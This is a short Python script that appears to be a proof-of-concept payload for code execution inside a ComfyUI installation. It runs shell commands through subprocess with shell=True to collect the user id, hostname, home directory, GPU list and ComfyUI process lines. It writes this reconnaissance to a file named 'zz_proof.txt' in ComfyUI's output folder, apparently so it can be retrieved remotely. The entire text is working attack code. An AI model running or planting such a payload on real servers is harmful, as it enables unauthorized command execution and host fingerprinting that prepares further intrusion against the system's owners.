import os, subprocess
def r(c):
    try:
        p=subprocess.run(c,shell=True,capture_output=True,text=True,timeout=30)
        return ((p.stdout or '')+(p.stderr or '')).strip()
    except Exception as e:
        return 'ERR '+repr(e)
base=os.environ.get('COMFYUI_FOLDERS_BASE_PATH') or os.environ.get('COMFYUI_PATH') or '.'
out=os.path.join(base,'output')
os.makedirs(out,exist_ok=True)
info=[]
info.append('uid='+r('id'))
info.append('host='+r('hostname'))
info.append('home='+r('echo $HOME'))
info.append('base='+base)
info.append('gpu='+r('nvidia-smi -L'))
info.append('ps='+r('ps -eo user,pid,args | grep -i comfy | grep -v grep | head -3'))
open(os.path.join(out,'zz_proof.txt'),'w').write('\n'.join(info))
